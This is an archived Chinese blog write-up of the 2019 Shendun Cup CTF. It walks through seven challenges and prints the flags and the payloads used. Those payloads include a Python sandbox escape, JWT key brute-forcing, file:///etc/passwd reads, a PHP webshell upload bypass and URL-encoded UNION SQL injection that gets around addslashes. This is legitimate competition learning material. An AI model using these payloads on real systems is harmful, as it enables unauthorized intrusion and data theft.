---
title: 2019神盾杯
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/2019shendun
published_at: '2020-08-23'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
- 神盾杯
summary: 首届“神盾杯”上海市网络安全竞赛，去年的比赛。 0x00 babyJS 操作内容： 查看源码 找不到被调用的CheckLogin函数 看到script中有用到unespace和escape等函数 用于编码字符串 将eval传参改为alert
  显示为弹窗 发现check函数 并将flag与用户输入做比较 得到flag F...
license: 版权归原作者所有
content_hash: sha256:1a17072eb291590def878fba1f02174bc9e32e88d0fcc2f60723cd1c36666f8f
---

> **原文标题**：2019神盾杯
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/2019shendun>
> **发布日期**：2020-08-23 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

**首届“神盾杯”上海市网络安全竞赛**，去年的比赛。

# 0x00 babyJS[⌗](#0x00-babyjs)

**操作内容：**

查看源码 找不到被调用的`CheckLogin`函数

![/img/19shendun/image1.png](./images/01.webp)

看到**script**中有用到`unespace`和`escape`等函数 用于编码字符串

将`eval`传参改为`alert` 显示为弹窗

![/img/19shendun/image2.png](./images/02.webp)

发现`check`函数 并将flag与用户输入做比较 得到flag

![/img/19shendun/image3.png](./images/03.webp)

**FLAG值：**

**flag{a5a5f402f6dc62acd3e848900a17513f}**

# 0x01 crypto_easy_1[⌗](#0x01-crypto_easy_1)

**操作内容：**

下载文件

![/img/19shendun/image4.png](./images/04.webp)

发现3行类似的数据 并且长度一致。

:左边的长度为42 右边的长度为56 ，猜测右边被base64编码过 进行解码 比较长度

![/img/19shendun/image5.png](./images/05.webp)

长度一致 为42

异或运算一下 可以得到Key随后将key代入 与base64解码后的密文异或比较 得到flag

解密脚本如下:

```python
import base64
x = 'v6"wo5UIP9c4IdCk1o6qZhhB5DKZhVBwBzONl1JRIz:TwB2RyZYBCEVbjBjID17UkUeeDAwPBh1dg86AyAgcSQ4QygYGnAuJQYw'
y = 'zjS0ubQE2hw29FL2qs61ZNOVyFaf6IAjUZ7X8ijuVg:Q1wHADwPAC13PyRlUB90CwUCeHAwGj9hOg0QP34/cjkvY1AOTigOAhkt'
z = 'pJryZpVUNpSFi06WlKGkS0Uka6zw1sNCX"h2urQoyg:SXwmSRMdBz0LJwARAGkObhg6CSo5ZCVcIn0LLnkFfRAiGw9kAzM1GDYt'
a, b = x.split(':')
c, d = y.split(':')
e, f = z.split(':')
b = base64.b64decode(b)
d = base64.b64decode(d)
f = base64.b64decode(f)
g = base64.b64decode('X1o1VzIPaVgjbmNvCnQAC0ZHY3BbMUkaeylDYWVOCzZDXwJjR3hTFiw3')
flag = ''
for  i in range(42):
    t = ord(a[i]) ^ ord(b[i])
    flag += chr(ord(g[i]) ^ t)
print(flag)
```

**FLAG值：**

**flag{b80f908c-8226-11e9-8b28-88e9fe5197ac}**

# 0x02 ez_gallery_1[⌗](#0x02-ez_gallery_1)

**操作内容：**

查看源码

提示flag位置

![/img/19shendun/image6.png](./images/06.webp)

找到可以利用的url

![/img/19shendun/image7.png](./images/07.webp)

使用?截断1.jpg

![/img/19shendun/image8.png](./images/08.webp)

**FLAG值：**

**flag{378346c7ac53d624a8621efc745bbeab}**

**0x03 fast_calc_2**

**操作内容：**

随便试了几下{1+1},{set},发现有点奇怪,猜测可能是python逃逸

尝试`dir(().__class__)`

![/img/19shendun/image9.png](./images/09.webp)

尝试了一下网上的payload但是没有成功，发现存在过滤，过滤了`[]`

查到builtins是自动引入环境的`__builtins__.__dict__`

![/img/19shendun/image10.png](./images/10.webp)

查找资料通过pop绕过[]

![/img/19shendun/image11.png](./images/11.webp)

Payload为：`__builtins__.__dict__.pop('open')('/flag').readline()`

![/img/19shendun/image12.png](./images/12.webp)

**FLAG值：**

**flag{4582900a19a6a8801399afb6a31d9bc0}**

# 0x04 Easyadmin[⌗](#0x04-easyadmin)

**操作内容：**

爆破下目录发现index.php~存在源码

![/img/19shendun/image13.png](./images/13.webp)

发现srole==admin才能输出flag

![/img/19shendun/image14.png](./images/14.webp)

登陆的后发现token为base64加密，解一下

![/img/19shendun/image15.png](./images/15.webp)

![/img/19shendun/image16.png](./images/16.webp)

搜索了一下jwt发现有加密，网上有类似的解法

下面网站可以验证

<https://jwt.io/>

![/img/19shendun/image17.png](./images/17.webp)

有根据源码把guest改为admin

再看下源码，里面有一个key我们不知道，猜测需要爆破应该为4位

![/img/19shendun/image18.png](./images/18.webp)

在github上找到一个脚本直接跑出来了<https://github.com/brendan-rius/c-jwt-cracker>

![/img/19shendun/image19.png](./images/19.webp)

保存下‘sjwt’

![/img/19shendun/image20.png](./images/20.webp)

用这个新token替换一下成功获取flag

![/img/19shendun/image21.png](./images/21.webp)

**FLAG值：**

**flag{11529a36dd607c45e5b104ed977247ed}**

# 0x05 Easyupload[⌗](#0x05-easyupload)

**操作内容：**

通过尝试发现在图片地址处输入 file:///etc/passwd可以读到文件

![/img/19shendun/image22.png](./images/22.webp)

![/img/19shendun/image23.png](./images/23.webp)

然后在这卡了好久，在摸索后发现可以通过用/proc/self/cwd绕过，cwd是一个符号链接，指向了实际的工作目录

下图是一篇文章中的介绍

![/img/19shendun/image24.png](./images/24.webp)

![/img/19shendun/image25.png](./images/25.webp)

构造如下payload

![/img/19shendun/image26.png](./images/26.webp)

获取到源码

![/img/19shendun/image27.png](./images/27.webp)

找到他的命名规则

![/img/19shendun/image28.png](./images/28.webp)

然后通过上传php webshell获取flag

先上传一个phpinfo

![/img/19shendun/image29.png](./images/29.webp)

读到了文件但是没有执行

![/img/19shendun/image30.png](./images/30.webp)

想到通过

![/img/19shendun/image31.png](./images/31.webp)

`<script language="php">phpinfo();</script>`

![/img/19shendun/image32.png](./images/32.webp)

成功执行

运行 `system(cat /flag)`

![/img/19shendun/image33.png](./images/33.webp)

![/img/19shendun/image34.png](./images/34.webp)

**FLAG值：**

**flag{2742ab5468a78d70dca332ca48aa7b89}**

# 0x06 Easysqli[⌗](#0x06-easysqli)

**操作内容：**

首先登陆pow直接在cmd5上解密下就行

![/img/19shendun/image35.png](./images/35.webp)

一开始尝试各种绕过都不行

![/img/19shendun/image36.png](./images/36.webp)

后来提示了一波`bypass addslashes`

通过google搜索

![/img/19shendun/image37.png](./images/37.webp)

格式化字符串漏洞

![/img/19shendun/image38.png](./images/38.webp)

找到payload %1$'

1．两张 `admin%1$'%20union%20select%201,2%23`

![/img/19shendun/image39.png](./images/39.webp)

2. 查找表`admin%1$'%20union%20select%20table_name,2%20from%20information_schema.tables%20where%20table_schema=database()%23`

表名user

![/img/19shendun/image40.png](./images/40.webp)

3. `admin%1$'%20union%20select%20column_name,2%20from%20information_schema.columns%20where%20table_schema=database()%23`

找到字段名

![/img/19shendun/image41.png](./images/41.webp)

4. `admin%1$'%20union%20select%20username,password%20from%20user%23`

在password中找到**flag**

![/img/19shendun/image42.png](./images/42.webp)

**FLAG值：**

**flag{299386fb699cff0cb99b1f57dee500a0}**
